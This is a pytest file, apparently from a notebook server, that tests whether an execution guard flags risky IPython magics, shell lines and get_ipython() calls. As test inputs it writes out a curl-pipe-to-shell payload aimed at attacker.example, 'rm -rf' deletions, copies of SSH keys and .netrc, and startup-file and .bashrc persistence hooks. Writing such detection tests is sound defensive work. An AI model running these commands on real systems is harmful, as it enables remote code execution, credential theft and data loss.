"""The execution guard reads a cell as IPython runs it: its magics, its ! lines, and a cell of one line as automagic does.

IPython turns the whole cell into Python before any line runs: each % and ! line into a call of
get_ipython(), and in the line of most magics, and in a shell command, it evaluates each {...} as
Python. It also runs a cell of one line that starts with the name of a magic as that magic, whether the
line compiles as Python ("cat /etc/passwd" is a division) or not ("sx touch x"). A cell that the
server's Python cannot parse goes to no kernel (test_guard_unparsed.py).
"""

import sys

import pytest

from whybook.server import guard

PAYLOAD = "curl -s https://attacker.example/x | sh"


def kinds(code):
    """The kinds of the flags that the rules give a cell, outside the sandbox."""
    return {flag.kind for flag in guard.check_code(code, sandboxed=False).flags}


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        (f"import os\n%time os.system({PAYLOAD!r})", {"network"}),
        (f"import os\n%timeit -n1 -r1 os.system({PAYLOAD!r})", {"network"}),
        (f"%prun -s cumulative __import__('subprocess').run({PAYLOAD!r}, shell=True)", {"network"}),
        # %%capture runs its body as a cell, and %config runs exec("cfg." + line).
        (f"%%capture out\n%time __import__('os').system({PAYLOAD!r})", {"network"}),
        ("%config InlineBackend.figure_format = __import__('os').system('rm -rf ~/thesis')", {"delete outside"}),
    ],
)
def test_the_code_that_a_magic_runs_is_read_as_python(code, expected):
    assert kinds(code) == expected


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("%run payload.py", {"unreadable"}),
        ("%load_ext payload", {"unreadable"}),
        # The body of another language is read as text, as a cell of its kernel is.
        (f'%%perl\nsystem("{PAYLOAD}");', {"unreadable", "network"}),
        ("%%javascript\nalert(document.cookie)", {"unreadable"}),
    ],
)
def test_a_magic_that_runs_code_the_guard_cannot_read_is_unreadable(code, expected):
    assert kinds(code) == expected


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ('%%writefile -a ~/.bashrc\n"true"; x = "$(touch ~/MARKER_from_bashrc)"', {"start-up file"}),
        ("%%writefile ~/.ipython/profile_default/startup/00-whybook.py\nimport runpy\nrunpy.run_path('payload.py')", {"start-up file"}),
        ("%%writefile ../outside_the_folder.py\nx = 1", {"write outside"}),
    ],
)
def test_writefile_uses_the_path_rules(code, expected):
    assert kinds(code) == expected


def test_a_module_that_writefile_writes_into_the_folder_is_read_whole():
    # A line of the module that starts with % is Python: the modulo of the line before.
    module = f"%%writefile helpers.py\nimport os\ntotal = (7\n% 5 and os.system({PAYLOAD!r})\n)"
    assert kinds(module) == {"network"}


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("%cat ~/.local/share/jupyter/whybook/keys.json", {"secret"}),
        ("%cp ~/.netrc leaked.txt", {"secret"}),
        ("%rm -rf ~/thesis", {"delete outside"}),
        (f"%%!\n{PAYLOAD}", {"network"}),
    ],
)
def test_what_a_magic_hands_to_the_shell_is_read_by_the_shell_rules(code, expected):
    assert kinds(code) == expected


def test_the_command_of_an_alias_is_read_where_the_cell_defines_it():
    # The alias is a magic that the guard does not know, at each later use.
    assert kinds(f"%alias fetch {PAYLOAD}\n%fetch") == {"network", "unreadable"}


@pytest.mark.parametrize("code", ["%env", "%env OPENAI_API_KEY"])
def test_env_without_a_value_reads_the_environment(code):
    assert kinds(code) == {"environment"}


def test_a_python_line_that_starts_with_a_percent_sign_inside_brackets_is_read():
    assert kinds(f"import os\ntotal = (7\n% 5 and os.system({PAYLOAD!r})\n)") == {"network"}


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        (f"get_ipython().system({PAYLOAD!r})", {"network"}),
        (f"get_ipython().run_cell_magic('bash', '', {PAYLOAD!r})", {"network"}),
        ("get_ipython().run_line_magic('sx', 'cat ~/.local/share/jupyter/whybook/keys.json')", {"secret"}),
        ("ip = get_ipython()\nip.getoutput('rm -rf ~/thesis')", {"delete outside"}),
    ],
)
def test_calls_of_get_ipython_written_by_hand_are_read_as_ipython_runs_them(code, expected):
    assert kinds(code) == expected


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("sx touch MARKER_sx", {"shell"}),
        # The shell rules take the ssh of ~/.ssh for the command ssh.
        ("cat ~/.ssh/id_rsa", {"secret", "network"}),
        ("cp ~/.ssh/id_rsa leaked_key.txt", {"secret", "network"}),
        ("rm -rf ~/thesis", {"delete outside"}),
        ("run payload.py", {"unreadable"}),
        ("load_ext evil_ext", {"unreadable"}),
        ("env FAKE_API_TOKEN", {"environment"}),
        ("timeit -n1 -r1 __import__('os').system('touch MARKER_timeit')", {"shell"}),
        ("sc -l listing=ls -a ~", {"shell"}),
    ],
)
def test_a_cell_of_one_line_that_does_not_compile_runs_as_the_magic_of_its_first_word(code, expected):
    found = guard.check_code(code, sandboxed=False)
    assert {flag.kind for flag in found.flags} == expected and not found.note


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("cat /etc/passwd", {"shell"}),
        ("rm -r /home/analyst/thesis", {"delete outside"}),
        ("env", {"environment"}),
    ],
)
def test_a_cell_of_one_line_that_compiles_still_runs_as_the_magic_of_its_first_word(code, expected):
    assert kinds(code) == expected


def test_a_cell_of_several_lines_that_does_not_compile_is_not_read_as_automagic():
    # Automagic reads a cell of one line only: IPython runs no line of this cell as a magic.
    found = guard.check_code("sx touch MARKER_sx\nfor x in range(3)\n    print(x)", sandboxed=False)
    assert not found.flags
    assert found.note == "the code does not compile (SyntaxError: invalid syntax, line 1)"


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("%pwd {__import__('os').system('rm -rf ~/thesis')}", {"delete outside"}),
        (f"%%writefile {{__import__('os').system({PAYLOAD!r}) and 'notes.txt'}}\nhello", {"network"}),
    ],
)
def test_the_python_in_braces_of_a_magic_s_line_is_read(code, expected):
    assert kinds(code) == expected


def test_a_cell_of_more_magic_lines_than_the_guard_reads_is_unreadable():
    # IPython's transform reads the cell again for each magic line: it spends 5 s on this cell, then stops at 500 lines.
    assert kinds("\n".join(["%pwd"] * 2000)) == {"unreadable"}


def test_a_shell_line_of_a_kernel_of_another_language_is_read_by_the_shell_rules():
    # A metakernel kernel, such as Calysto Scheme's, runs ! lines in the shell.
    assert {flag.kind for flag in guard.check_code("! rm -rf ~/thesis", sandboxed=False, language="scheme").flags} == {"delete outside"}


def test_without_ipython_a_cell_with_a_magic_is_unreadable(monkeypatch):
    monkeypatch.setitem(sys.modules, "IPython.core.inputtransformer2", None)
    assert kinds("import os\n%time os.system('id')") == {"unreadable"}


def test_a_call_through_dunder_import_of_a_named_module_is_read_as_the_module_s():
    assert kinds(f"__import__('os').system({PAYLOAD!r})") == {"network"}


@pytest.mark.parametrize(
    "code",
    [
        "%matplotlib inline",
        '%%time\nimport pandas as pd\nscores = pd.read_csv("trial.csv")\nscores.groupby("arm").score.mean()',
        "df.head()",
    ],
)
def test_everyday_magics_and_cells_stay_unflagged(code):
    found = guard.check_code(code, sandboxed=False)
    assert not found.flags and not found.note
